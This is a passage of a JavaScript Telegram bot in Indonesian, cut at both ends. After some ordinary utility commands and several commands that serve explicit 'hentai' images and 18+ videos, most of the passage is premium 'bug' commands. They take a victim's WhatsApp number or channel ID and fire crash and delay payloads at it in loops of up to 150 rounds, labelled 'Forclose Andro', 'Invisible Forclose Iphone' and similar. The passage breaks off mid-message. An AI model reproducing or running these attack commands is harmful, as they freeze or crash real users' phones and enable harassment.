  if (args.length < 2) return ctx.reply("❌ Format salah! /cekidch <link_channel>");
  
  const link = args[1];

  // Validasi link channel WA
  if (!link.includes("https://whatsapp.com/channel/")) {
    return ctx.reply("❌ Link channel tidak valid!");
  }

  try {
    // Ambil kode undangan dari link
    const inviteCode = link.split("https://whatsapp.com/channel/")[1];

    // Ambil metadata channel WA via Baileys
    const res = await zenxy.newsletterMetadata("invite", inviteCode);

    // Format teks hasil
    const teks = `
📡 *Data Channel WhatsApp*
━━━━━━━━━━━━━━━━━━
🆔 *ID:* ${res.id}
📛 *Nama:* ${res.name}
👥 *Total Pengikut:* ${res.subscribers}
📊 *Status:* ${res.state}
✅ *Verified:* ${res.verification === "VERIFIED" ? "Terverifikasi" : "Belum Verif"}
`;

    // Kirim balasan ke Telegram
    await ctx.reply(teks, { parse_mode: "Markdown" });

  } catch (err) {
    console.error(err);
    ctx.reply("❌ Gagal mengambil data channel. Pastikan link benar dan WA bot online.");
  }
});

bot.command('mediafire', async (ctx) => {
    const args = ctx.message.text.split(' ').slice(1);
    if (!args.length) return ctx.reply('Gunakan: /mediafire <url>');

    try {
      const { data } = await axios.get(`https://www.velyn.biz.id/api/downloader/mediafire?url=${encodeURIComponent(args[0])}`);
      const { title, url } = data.data;

      const filePath = `/tmp/${title}`;
      const response = await axios.get(url, { responseType: 'arraybuffer' });
      fs.writeFileSync(filePath, response.data);

      const zip = new AdmZip();
      zip.addLocalFile(filePath);
      const zipPath = filePath + '.zip';
      zip.writeZip(zipPath);

      await ctx.replyWithDocument({ source: zipPath }, {
        filename: path.basename(zipPath),
        caption: '📦 File berhasil di-zip dari MediaFire'
      });

      
      fs.unlinkSync(filePath);
      fs.unlinkSync(zipPath);

    } catch (err) {
      console.error('[MEDIAFIRE ERROR]', err);
      ctx.reply('Terjadi kesalahan saat membuat ZIP.');
    }
  });
  
bot.command("catbox", checkPremium, async (ctx) => {
  const r = ctx.message.reply_to_message;
  if (!r) return ctx.reply("🪧 ☇ Format: /catbox ( reply dengan foto/video )");

  let fileId = null;
  if (r.video && r.video.length) {
    fileId = r.video[r.video.length - 1].file_id;
  } else if (r.video) {
    fileId = r.video.file_id;
  } else if (r.video_note) {
    fileId = r.video_note.file_id;
  } else {
    return ctx.reply("❌ ☇ Hanya mendukung foto atau video");
  }

  const wait = await ctx.reply("⏳ ☇ Mengambil file & mengunggah ke catbox");

  try {
    const tgLink = String(await ctx.telegram.getFileLink(fileId));

    const params = new URLSearchParams();
    params.append("reqtype", "urlupload");
    params.append("url", tgLink);

    const { data } = await axios.post("https://catbox.moe/user/api.php", params, {
      headers: { "content-type": "application/x-www-form-urlencoded" },
      timeout: 30000
    });

    if (typeof data === "string" && /^https?:\/\/files\.catbox\.moe\//i.test(data.trim())) {
      await ctx.reply(data.trim());
    } else {
      await ctx.reply("❌ ☇ Gagal upload ke catbox" + String(data).slice(0, 200));
    }
  } catch (e) {
    const msg = e?.response?.status
      ? `❌ ☇ Error ${e.response.status} saat unggah ke catbox`
      : "❌ ☇ Gagal unggah coba lagi.";
    await ctx.reply(msg);
  } finally {
    try { await ctx.deleteMessage(wait.message_id); } catch {}
  }
});

bot.command('iqc', async (ctx) => {
  try {
    const args = ctx.message.text.split(' ').slice(1);
    if (args.length < 3) {
      return ctx.reply('Gunakan format:\n/iqc <pesan> <baterai> <operator>\n\nContoh:\n/iphone Halo dunia 87 Telkomsel');
    }

    // Gabung argumen, misalnya: [ 'Halo', 'dunia', '87', 'Telkomsel' ]
    const battery = args[args.length - 2];       // misal 87
    const carrier = args[args.length - 1];       // misal Telkomsel
    const text = args.slice(0, -2).join(' ');    // sisanya jadi pesan
    const time = new Date().toLocaleTimeString('id-ID', { hour: '2-digit', minute: '2-digit' });

    await ctx.reply('⏳ Membuat quoted message gaya iPhone...');

    // 🔗 Build API URL
    const apiUrl = `https://brat.siputzx.my.id/iphone-quoted?time=${encodeURIComponent(time)}&messageText=${encodeURIComponent(text)}&carrierName=${encodeURIComponent(carrier)}&batteryPercentage=${encodeURIComponent(battery)}&signalStrength=4&emojiStyle=apple`;

    // Ambil hasil gambar dari API
    const response = await axios.get(apiUrl, { responseType: 'arraybuffer' });
    const buffer = Buffer.from(response.data, 'binary');

    // Kirim gambar hasil API ke user
    await ctx.replyWithPhoto({ source: buffer }, { caption: `📱 iPhone quote dibuat!\n🕒 ${time}` });
  } catch (err) {
    console.error('❌ Error case /iqc:', err);
    await ctx.reply('Terjadi kesalahan saat memproses gambar.');
  }
});

bot.command('gpt4o', async (ctx) => {
    const text = ctx.message.text.split(' ').slice(1).join(' ');
    if (!text) return ctx.reply('Penggunaan: /gpt4o <teks>');

    try {
      const res = await fetch(`https://fastrestapis.fasturl.cloud/aillm/gpt-4o-turbo?ask=${encodeURIComponent(text)}`);
      const json = await res.json();

      if (!json || !json.result) {
        return ctx.reply('Gagal mendapatkan balasan dari AI.');
      }

      const replyText = `*B O C C H I   -   M D*\n\n\`\`\`\n${json.result}\n\`\`\``;

      await ctx.reply(replyText, { parse_mode: 'Markdown' });
    } catch (err) {
      console.error(err);
      ctx.reply('Terjadi kesalahan saat memproses permintaan.');
    }
  });

//Tools 18+
bot.command('videobkp', async (ctx) => {
  // Kirim pesan loading
  const loadingMsg = await ctx.reply('🔄 Loading video... Tunggu sebentar!');
  
  const getRandomVideo = () => videoList[Math.floor(Math.random() * videoList.length)];
  const pick = getRandomVideo();
  
  try {
    // Gunakan approach direct URL tanpa download
    await ctx.replyWithVideo(pick.url, {  // Langsung pass URL string, bukan object
      caption: '🎬 Video special untuk kamu!',
      reply_markup: {
        inline_keyboard: [[{ text: '➡️ Next Video', callback_data: 'video_next' }]]
      }
    });
    
    // Hapus pesan loading
    await ctx.deleteMessage(loadingMsg.message_id);
    
  } catch (err) {
    console.error('[VIDEO ERROR]', err.message);
    await ctx.editMessageText('❌ Gagal mengirim video. Coba lagi nanti.', {
      chat_id: ctx.chat.id,
      message_id: loadingMsg.message_id
    });
  }
});

bot.action('video_next', async (ctx) => {
  const getRandomVideo = () => videoList[Math.floor(Math.random() * videoList.length)];
  
  try {
    await ctx.answerCbQuery();
    
    // Kirim loading untuk next
    const loadingMsg = await ctx.reply('🔄 Loading video berikutnya...');
    
    await ctx.deleteMessage(); // Delete message lama
    
    const pick = getRandomVideo();
    await ctx.replyWithVideo(pick.url, {  // Direct URL
      caption: '🎬 Video berikutnya!',
      reply_markup: {
        inline_keyboard: [[{ text: '➡️ Next Video', callback_data: 'video_next' }]]
      }
    });
    
    await ctx.deleteMessage(loadingMsg.message_id);
    
  } catch (err) {
    console.error('[VIDEO NEXT ERROR]', err.message);
    await ctx.answerCbQuery('❌ Error loading video', { show_alert: true });
  }
});

const listHentai = [
  {"url": "https://files.catbox.moe/5wt81f.jpg"},
  {"url": "https://files.catbox.moe/xdqj22.jpg"},
  {"url": "https://files.catbox.moe/lvafhj.jpg"},
  {"url": "https://files.catbox.moe/em6j1f.jpg"},
  {"url": "https://files.catbox.moe/5bgyld.jpg"},
  {"url": "https://files.catbox.moe/orafro.jpg"},
  {"url": "https://files.catbox.moe/lcm9x3.jpg"},
  {"url": "https://files.catbox.moe/x3ux77.jpg"},
  {"url": "https://files.catbox.moe/f5ucmj.jpg"},
  {"url": "https://files.catbox.moe/djq46h.jpg"},
  {"url": "https://files.catbox.moe/0bf9b5.jpg"},
  {"url": "https://files.catbox.moe/0bf9b5.jpg"},
  {"url": "https://files.catbox.moe/w0225y.jpg"},
  {"url": "https://files.catbox.moe/fqm5fg.jpg"},
  {"url": "https://files.catbox.moe/itv3b0.jpg"},
  {"url": "https://files.catbox.moe/s45bdq.jpg"},
  {"url": "https://files.catbox.moe/omhwvo.jpg"},
  {"url": "https://files.catbox.moe/8eaqrj.jpg"},
  {"url": "https://files.catbox.moe/fstacw.jpg"},
  {"url": "https://files.catbox.moe/fstacw.jpg"},
  {"url": "https://files.catbox.moe/e99emf.jpg"}
]

bot.command('hentai', async (ctx) => {
  const loadingMsg = await ctx.reply('🔄 Loading hentai...');
  
  const getRandom = () => listHentai[Math.floor(Math.random() * listHentai.length)];
  const pick = getRandom();
  
  try {
    await ctx.replyWithPhoto(pick.url, {
      caption: 'Hentai untuk anda🤤',
      reply_markup: {
        inline_keyboard: [[{ text: '➡️ Next Hentai', callback_data: 'hentai_next' }]]
      }
    });
    
    await ctx.deleteMessage(loadingMsg.message_id);
  } catch (err) {
    console.error('[HENTAI ERROR]', err.message);
    await ctx.editMessageText('❌ Gagal mengirim hentai. Coba lagi nanti.', {
      chat_id: ctx.chat.id,
      message_id: loadingMsg.message_id
    });
  }
});

bot.action('hentai_next', async (ctx) => {
  const getRandom = () => listHentai[Math.floor(Math.random() * listHentai.length)];
  
  try {
    await ctx.answerCbQuery();
    
    const loadingMsg = await ctx.reply('🔄 Loading hentai berikutnya...');
    await ctx.deleteMessage();
    
    const pick = getRandom();
    await ctx.replyWithPhoto(pick.url, {
      caption: 'Hentai selanjutnya untuk anda🤤',
      reply_markup: {
        inline_keyboard: [[{ text: '➡️ Next Hentai', callback_data: 'hentai_next' }]]
      }
    });
    
    await ctx.deleteMessage(loadingMsg.message_id);
  } catch (err) {
    console.error('[HENTAI NEXT ERROR]', err.message);
    await ctx.answerCbQuery('❌ Error loading hentai', { show_alert: true });
  }
});

bot.command("anime", async (ctx) => {
  try { const { data } = await axios.get("https://api.waifu.pics/sfw/waifu"); await ctx.replyWithPhoto(data.url); }
  catch { ctx.reply("❌ Gagal mengambil gambar anime"); }
});
bot.command("waifu", async (ctx) => {
  try { const { data } = await axios.get("https://api.waifu.pics/sfw/waifu"); await ctx.replyWithPhoto(data.url,{caption:"🌸 Waifu (SFW)"}); }
  catch { ctx.reply("❌ Gagal mengambil waifu"); }
});

bot.command("animbrat", async (ctx) => {
    const args = ctx.message.text.split(" ").slice(1).join(" ");
    if (!args) {
      return ctx.reply(`❌ Masukkan teks untuk gambar!\n\nContoh:\n/animbrat Halo, aku user lucu | center | image`);
    }

    // Parsing format: /animbrat teks | posisi | mode
    const [text, position, mode] = args.split("|").map(v => v?.trim());

    if (!text) {
      return ctx.reply("❌ Teks tidak boleh kosong.");
    }

    try {
      const res = await axios.get("https://fastrestapis.fasturl.cloud/maker/animbrat", {
        responseType: "arraybuffer",
        params: {
          text,
          position: position || "center",
          mode: mode || "image"
        },
        headers: {
          accept: "image/png"
          // 'x-api-key': 'APIKEY' // opsional
        }
      });

      const buffer = Buffer.from(res.data, "binary");

      const fileType = (mode || "image").toLowerCase() === "animated" ? "video" : "video";
      const caption = `🎭 Anime Brat\n📝 Teks: ${text}\n📍 Posisi: ${position || "center"}\n🎞️ Mode: ${mode || "image"}`;

      if (fileType === "video") {
        await ctx.sendVideo({ source: buffer }, { caption });
      } else {
        await ctx.replyWithAnimation({ source: buffer }, { caption });
      }
    } catch (err) {
      console.error(err?.response?.data || err.message);
      ctx.reply("❌ Gagal membuat gambar Anime Brat. Pastikan format benar atau coba lagi nanti.");
    }
  });

const Owner = "zeinabdilah333-cloud";
const Repo = "autoupdateSoul";
const BranchPath = "main/KingSoul.js";
const DEFAULT_RAW_URL = `https://raw.githubusercontent.com/${Owner}/${Repo}/${BranchPath}`

const BOT_FILE = path.join(__dirname, 'KingSoul.js');
const BACKUP_FILE = path.join(__dirname, 'KingSoul.js.bak')

async function downloadFile(url, outputPath) {
  const writer = fs.createWriteStream(outputPath);
  const response = await axios({
    method: 'get',
    url: url,
    responseType: 'stream',
  });
  response.data.pipe(writer);
  return new Promise((resolve, reject) => {
    writer.on('finish', resolve);
    writer.on('error', reject);
  });
}


bot.onText(/\/autoUpdate/, async (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;

  if (!isOwner(msg.from.id)) {
    return bot.sendMessage(chatId, '❌ Perintah ini hanya untuk owner bot.', { parse_mode: 'Markdown' });
  }

  await bot.sendMessage(chatId, '🔄 *Memulai update dari repo...*', { parse_mode: 'Markdown' });
  await bot.sendMessage(chatId, `📦 Repo: \`${Owner}/${Repo}\`\n📁 File: \`${BranchPath}\``, { parse_mode: 'Markdown' });

  try {
    if (fs.existsSync(BOT_FILE)) {
      fs.copyFileSync(BOT_FILE, BACKUP_FILE);
      await bot.sendMessage(chatId, '✅ Backup file lama berhasil (index.js.bak)');
    }
    await bot.sendMessage(chatId, '📥 Mengunduh file baru dari GitHub...');
    await downloadFile(DEFAULT_RAW_URL, BOT_FILE);
    await bot.sendMessage(chatId, '✅ File baru berhasil diunduh.');
    await bot.sendMessage(chatId, '♻️ Bot akan *restart* dalam 3 detik...', { parse_mode: 'Markdown' });
    setTimeout(() => {
      process.exit(0);
    }, 3000);

  } catch (error) {
    console.error('Update error:', error);
    await bot.sendMessage(chatId, `❌ Gagal update: ${error.message}\n\nMengembalikan ke versi sebelumnya...`);

    if (fs.existsSync(BACKUP_FILE)) {
      fs.copyFileSync(BACKUP_FILE, BOT_FILE);
      await bot.sendMessage(chatId, '✅ Versi sebelumnya dipulihkan.');
    }
  }
});

bot.onText(/\/cekrepo/, async (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  if (!isOwner(msg.from.id)) return bot.sendMessage(chatId, '❌ Hanya owner.');
  bot.sendMessage(chatId, `🔗 Raw URL:\n\`${DEFAULT_RAW_URL}\``, { parse_mode: 'Markdown' });
});


//Tamat

bot.command("xbugs", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /xbugs 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay Hard
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 100; i++) {
    await SixbBlank(sock, target);
    await sleep(400);
    await VtxBlankAndroVersi1(sock, target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay Hard 
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("xkill", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /xkill 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay X Bludo 
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 120; i++) {
    await SixbBlank(sock, target);
    await sleep(400);
    await YxGInfoNe(target);
    await sleep(1000);
    await YxGInfoNe(target);
    await sleep(1500);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay X Bludo 
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("xynerx", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /xynerx 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Forclose Andro
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 51; i++) {
    await KartuPy(sock, target);
    await sleep(400);
    await KartuPy(sock, target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Forclose Andro
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("zypherx", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /zypherx 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay Hard V2 
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 130; i++) {
    await callCrash(sock, target, isVideo = false);
    await sleep(400);
    await callCrash(sock, target, isVideo = false);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay Hard V2 
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("fcsaluran", checkWhatsAppConnection, checkPremium, checkCooldown, async ctx => {
    
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply(
      `❌ Syntax Error!\n\nUse : /fcsaluran <id channel>\nExample : /fcsaluran 120363×××\n\n© 𖣂-Dark. ẽscãnnõr. ϟ`
    );

    let target = q.replace(/[^0-9]/g, '') + "@newsletter";

    const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Forclose Saluran
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${target}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 150; i++) {
    await FcCh(target);
    await sleep(400);
    await FcCh(target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Forclose Saluran
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${target}` }
      ]]
    }
  });
});

    
bot.command("xflow", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /xflow 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Invisible Forclose Iphone
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 100; i++) {
    await KartuPy(sock, target);
    await sleep(400);
    await KartuPy(sock, target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Invisible Forclose Iphone
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("xenon", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /xenon 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Forclose iPhone Anti ban
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 100; i++) {
    await SixbBlank(sock, target);
    await sleep(400);
    await Yrp(target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Forclose iPhone Anti ban
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("xblank", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /xblank 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: BlankUi/StukLogo
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 120; i++) {
    await SixbBlank(sock, target);
    await sleep(400);
    await Yrp(target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: BlankUi/StukLogo
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("spmdelayinv", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /spmdelayinv 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Spam Delay InvisHard
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 20; i++) {
    await OtaxAyunBelovedX(sock, target, true);
    await sleep(400);
    await delayhard2025(sock, target, true);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Spam Delay InvisHard
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("delaytif", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /delaytif 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay Notif
ﾒ.- Status: Process`,
